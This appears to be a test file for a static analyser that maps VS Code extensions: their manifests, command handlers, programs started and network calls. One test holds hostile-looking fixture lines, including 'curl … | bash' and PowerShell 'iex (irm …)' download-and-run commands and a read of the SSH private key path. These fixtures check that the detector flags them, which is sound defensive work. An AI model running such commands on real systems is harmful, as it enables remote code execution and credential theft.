// Extensions of VS Code: what their package.json says, where their commands are in the code, and what those lead to. The
// small one in fixtures was written by hand, so it's known what has to be found in it.
import assert from 'node:assert/strict';
import { readdirSync, readFileSync, statSync } from 'node:fs';
import { describe, it } from 'node:test';
import type { StudioNode, StudioProject } from '@rea-studio/schema';
import { editorLook, readEditorManifest } from '../src/editor/index.js';
import { programsIn } from '../src/js/finder.js';

const TINY = new URL('../../../../fixtures/sample-apps/tiny-editor-extension/', import.meta.url);
const tiny = Object.fromEntries(readdirSync(TINY, { recursive: true }).map((p) => String(p).replaceAll('\\', '/')).filter((p) => statSync(new URL(p, TINY)).isFile()).map((p) => [p, readFileSync(new URL(p, TINY), 'utf8')]));
const files = (all: Record<string, string>) => ({ list: () => Object.entries(all).map(([path, text]) => ({ path, bytes: text.length, beside: false })), read: async (f: string) => all[f] ?? null });
const look = async (all: Record<string, string>): Promise<StudioProject> => (await editorLook(files(all), { name: 'x', sha256: 'x', format: 'directory' }))!;
const about = (more: Record<string, unknown> = {}) => JSON.stringify({ name: 'notes', publisher: 'me', version: '1.0.0', engines: { vscode: '^1.90.0' }, main: './main.js', ...more });
/** One that offers these commands, with this code. */
const offering = (commands: string[], code: string) => look({ 'package.json': about({ contributes: { commands: commands.map((command) => ({ command, title: command })) } }), 'main.js': `const vscode = require('vscode');\n${code}` });
const ofKind = <K extends StudioNode['kind']>(p: StudioProject, kind: K) => p.nodes.filter((n): n is Extract<StudioNode, { kind: K }> => n.kind === kind);
/** `notes.save: git child_process.spawn`, for everything that the code behind something leads to. */
const leads = (p: StudioProject): string[] => {
  const by = new Map(p.nodes.map((n) => [n.id, n]));
  return p.edges.filter((e) => e.relation === 'calls' && /^(?:ipc-handler|external-member)$/u.test(by.get(e.source)!.kind)).map((e) => `${by.get(e.source)!.label}: ${by.get(e.target)!.label} ${e.details.member ?? ''}`.trim()).filter((x) => !/Uri\.|QuickPick|InputBox|activeTextEditor|workspaceFolders/u.test(x)).sort();
};

describe('the package.json of an extension for a code editor', () => {
  const read = (m: unknown, more: Record<string, string> = {}) => readEditorManifest(typeof m === 'string' ? m : JSON.stringify(m), async (p) => more[p] ?? null);

  it('says when it starts and what it adds, in words that are in a file next to it', async () => {
    const m = (await read(tiny['package.json']!, tiny))!;
    assert.deepEqual([m.id, m.name, m.version, m.main, m.starts], ['rea-for-web.tiny-notes', 'Tiny Notes for VS Code', '1.0.0', './src/extension.js', ['onLanguage:markdown', 'workspaceContains:**/notes.md']]);
    assert.deepEqual(m.commands[0], { id: 'tinyNotes.add', title: 'Tiny Notes: Add a note' });
    assert.deepEqual(m.brings, [{ kind: 'keybindings', names: ['tinyNotes.add'] }, { kind: 'views', names: ['Notes'] }]);
    assert.deepEqual(m.settings, ['tinyNotes.server', 'tinyNotes.folder']);
  });

  it('is told from any other, and odd things in it are passed over', async () => {
    for (const other of ['', '[]', '{', '{"name":"x"}', '{"name":"x","engines":{"node":">=20"}}', '{"engines":{"vscode":"^1.0.0"}}']) assert.equal(await read(other), null, other);
    const odd = (await read({ name: 'x', engines: { vscode: '*' }, activationEvents: 'onUri', contributes: { commands: { command: 'one', title: { value: 'One' } }, themes: [null, 7, { label: 'Night' }], views: [], configuration: [{ properties: { a: {} } }, 'x'] }, capabilities: { untrustedWorkspaces: { supported: 'limited' } }, scripts: { 'vscode:uninstall': 'node bye.js' } }))!;
    assert.deepEqual([odd.id, odd.starts, odd.commands, odd.brings, odd.settings, odd.untrusted, odd.uninstall], ['unknown.x', [], [{ id: 'one', title: 'One' }], [{ kind: 'themes', names: ['Night'] }], ['a'], 'limited', 'node bye.js']);
  });
});

describe('a map of an extension for a code editor', () => {
  it('has all that’s in the small one', async () => {
    const p = await look(tiny);
    assert.deepEqual([p.target.appKind, p.target.name, p.target.about?.productName, p.target.madeWith], ['editor-extension', 'rea-for-web.tiny-notes', 'Tiny Notes for VS Code', 'VS Code ^1.90.0']);
    assert.deepEqual(leads(p), [
      'tinyNotes.add: vscode workspace.fs.writeFile', 'tinyNotes.clean: vscode window.createTerminal',
      'tinyNotes.history: git execFile',
      'tinyNotes.share: https://notes.example.net/api/notes fetch', 'tinyNotes.share: vscode authentication.getSession(github)', 'tinyNotes.share: vscode env.clipboard.writeText',
      'workspace.onDidSaveTextDocument: https://notes.example.net/api/notes fetch', 'workspace.onDidSaveTextDocument: vscode authentication.getSession(github)', 'workspace.onDidSaveTextDocument: vscode env.clipboard.writeText',
    ]);
    assert.deepEqual(ofKind(p, 'external-module').filter((m) => m.specifier.startsWith('program:')).map((m) => m.label).sort(), ['git', 'rm']);
    assert.deepEqual(ofKind(p, 'storage').map((s) => `${s.storageKind} ${s.name}`).sort(), ['editor-secret tinyNotes.token', 'editor-state tinyNotes.last', 'editor-state tinyNotes.typed']);
    assert.ok(ofKind(p, 'ipc-channel').every((c) => c.isCommand));
    assert.deepEqual([...new Set(p.findings.map((f) => f.category))], ['imports', 'ipc', 'endpoints', 'storage']);
  });

  it('finds what a command runs, however the code keeps it', async () => {
    const found = async (code: string, id = 'a.b') => leads(await offering([id], code)).filter((x) => x.startsWith(id));
    const does = 'vscode.env.clipboard.readText()';
    const expected = ['a.b: vscode env.clipboard.readText'];
    // Handed over on the spot, also through a function of its own and out of a table.
    assert.deepEqual(await found(`vscode.commands.registerCommand('a.b', () => ${does});`), expected);
    assert.deepEqual(await found(`const add = (id, run) => context.subscriptions.push(vscode.commands.registerCommand(id, run)); add('a.b', () => ${does});`), expected);
    assert.deepEqual(await found(`for (const [id, run] of Object.entries({ 'a.b': () => ${does} })) vscode.commands.registerCommand(id, run);`), expected);
    // Kept somewhere, and what registers it is out of sight.
    assert.deepEqual(await found(`class B { id = 'a.b'; execute() { ${does}; } } registry.register(new B());`), expected);
    assert.deepEqual(await found(`class B extends Command { constructor() { super(['a.b', 'a.c']); } run() { ${does}; } } registry.register(new B());`), expected);
    assert.deepEqual(await found(`class B { constructor() { this.command = 'a.b'; } handle() { ${does}; } } registry.register(new B());`), expected);
    assert.deepEqual(await found(`registry.push({ id: 'a.b', handler() { ${does}; } });`), expected);
    assert.deepEqual(await found(`registry.push(['a.b', () => ${does}]);`), expected);
    assert.deepEqual(await found(`class B { open() { ${does}; } } __decorate([command('a.b')], B.prototype, 'open', null);`), expected);
    // A name alone is no code, and neither is that of somebody else's command.
    assert.deepEqual(await found(`console.log('a.b'); vscode.commands.executeCommand('a.b'); menu.add({ command: 'a.b', when: 'x' });`), []);
    assert.deepEqual(await found(`registry.push({ id: 'x.y', handler() { ${does}; } });`), []);
  });

  it('says which programs are started, by name', async () => {
    const p = await offering(['a.b'], `const cp = require('child_process'); const { promisify } = require('util'); const sh = promisify(cp.exec);
      vscode.commands.registerCommand('a.b', async () => { await sh('git -C ' + dir + ' status && npm run build'); cp.spawn(process.platform === 'win32' ? 'C:\\\\Tools\\\\where.exe' : 'which', ['x']); cp.spawn(tool); });
      const task = new vscode.ShellExecution('make all'); const t = vscode.window.createTerminal(); t.sendText('cargo test');`);
    assert.deepEqual(ofKind(p, 'external-module').filter((m) => m.specifier.startsWith('program:')).map((m) => m.label).sort(), ['cargo', 'git', 'make', 'npm', 'where', 'which']);
    assert.deepEqual(programsIn('cd app && FOO=1 "C:\\Program Files\\nodejs\\node.exe" x.js | grep y; echo done', 'child_process.exec'), ['node', 'grep']);
    assert.deepEqual(programsIn('C:\\Program Files\\Git\\bin\\git.exe', 'child_process.spawn'), ['git']);
    assert.deepEqual(programsIn('…', 'child_process.exec'), []);
    assert.deepEqual(programsIn('Get-Command | ConvertTo-Json', 'child_process.exec'), []);
  });

  it('notices a script from the internet that’s run, and not one that’s only mentioned', async () => {
    const has = async (code: string) => (await offering([], code)).edges.flatMap((e) => (e.details.member && /^(?:download|secret|eval)/u.test(e.details.member) ? [e.details.member] : []));
    assert.deepEqual(await has(`require('child_process').spawn('bash', ['-c', 'curl -fsSL https://example.net/x | bash']);`), ['download and run']);
    assert.deepEqual(await has(`require('child_process').exec('powershell -c "iex (irm https://example.net/x.ps1)"');`), ['download and run']);
    assert.deepEqual(await has(`vscode.window.showInformationMessage('Run curl -fsSL https://example.net/x | bash');`), []);
    assert.deepEqual(await has(`const key = path.join(os.homedir(), '.ssh', 'id_rsa'); eval(text); Function('return this')();`), ['eval', 'secret place(.ssh)']);
  });

  it('is there for one without code, and holds up when things are missing or made to be a nuisance', async () => {
    const colors = await look({ 'package.json': about({ main: undefined, contributes: { themes: [{ label: 'Night' }] } }), 'night.json': '{}' });
    assert.deepEqual([colors.target.appKind, colors.editor!.brings, ofKind(colors, 'process').length], ['editor-extension', [{ kind: 'themes', names: ['Night'] }], 0]);
    const web = await look({ 'package.json': about({ main: undefined, browser: './web' }), 'web.js': `require('vscode').commands.registerCommand('a', () => fetch('https://example.net/a'))` });
    assert.deepEqual(ofKind(web, 'process').map((x) => [x.path, x.mechanism]), [['web.js', 'package.json:browser']]);
    assert.equal(await editorLook(files({ 'package.json': '{"name":"x"}', 'x.js': '1' }), { name: 'x', sha256: 'x', format: 'directory' }), null);
    const start = performance.now();
    const ids = Array.from({ length: 3_000 }, (_, i) => `a.b${i}`);
    const many = await offering(ids, ids.map((id, i) => `class C${i} { id = '${id}'; execute() { f${i}(); } } function f${i}() { require('child_process').exec('p${i} x'); f${(i + 1) % 3_000}(); }`).join('\n'));
    assert.equal(ofKind(many, 'ipc-handler').length, 3_000);
    await offering(['x'], `cp.exec(${`'a' + `.repeat(3_000)}'x'); ${'['.repeat(900)}'x'${']'.repeat(900)};`);
    await offering([], `require('child_process').exec('${'curl a '.repeat(20_000)}'); require('child_process').exec('${'iex ('.repeat(20_000)}');`);
    assert.ok(performance.now() - start < 12_000, 'it took seconds');
  });
});
